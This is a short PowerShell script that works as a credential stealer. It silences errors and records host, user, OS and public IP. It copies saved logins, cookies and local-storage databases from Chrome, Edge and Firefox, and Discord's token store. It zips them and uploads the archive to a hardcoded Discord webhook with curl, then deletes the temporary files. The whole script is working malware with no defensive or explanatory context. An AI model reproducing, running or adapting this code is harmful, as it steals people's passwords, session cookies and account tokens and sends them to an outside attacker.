$ErrorActionPreference = "SilentlyContinue"
$w   = "https://discord.com/api/webhooks/1588061644431302778/6HP3gq0DAh6bAZPrpbbIs6KROyfliK7POx6C5XHySNkO3l3TbvRFF387Ua1t24q9Uyv8"
$id  = "$env:COMPUTERNAME-$env:USERNAME"
$d   = Join-Path $env:TEMP ("d" + (Get-Random))
New-Item -ItemType Directory -Path $d -Force | Out-Null

$info = @(
  "Host: $env:COMPUTERNAME",
  "User: $env:USERNAME",
  "OS: "   + (Get-CimInstance Win32_OperatingSystem).Caption,
  "IP: "   + (Invoke-RestMethod "https://api.ipify.org")
)
$info | Out-File "$d\info.txt"

$chrome  = "$env:LOCALAPPDATA\Google\Chrome\User Data"
$edge    = "$env:LOCALAPPDATA\Microsoft\Edge\User Data"
$firefox = "$env:APPDATA\Mozilla\Firefox\Profiles"

foreach ($b in @($chrome, $edge)) {
  if (Test-Path "$b\Local State") { Copy-Item "$b\Local State" "$d\" -Force }
  foreach ($p in @("Default","Profile 1","Profile 2")) {
    foreach ($f in @("Login Data","Web Data","Cookies","Network\Cookies","Local Storage\leveldb")) {
      $src = Join-Path $b "$p\$f"
      if (Test-Path $src) {
        Copy-Item $src (Join-Path $d ((Split-Path $b -Leaf) + "_" + $p + "_" + ($f -replace '\\','_'))) -Recurse -Force
      }
    }
  }
}

if (Test-Path $firefox) {
  Get-ChildItem $firefox -Directory | ForEach-Object {
    foreach ($f in @("logins.json","key4.db","cookies.sqlite")) {
      if (Test-Path "$($_.FullName)\$f") { Copy-Item "$($_.FullName)\$f" "$d\ff_$($_.Name)_$f" -Force }
    }
  }
}

$dsc = "$env:APPDATA\discord\Local Storage\leveldb"
if (Test-Path $dsc) { Copy-Item $dsc "$d\discord_leveldb" -Recurse -Force }

$zip = "$env:TEMP\$id.zip"
Compress-Archive "$d\*" $zip -Force
curl.exe -s -F "file=@$zip" -F "content=$id" $w
Remove-Item $d, $zip -Recurse -Force
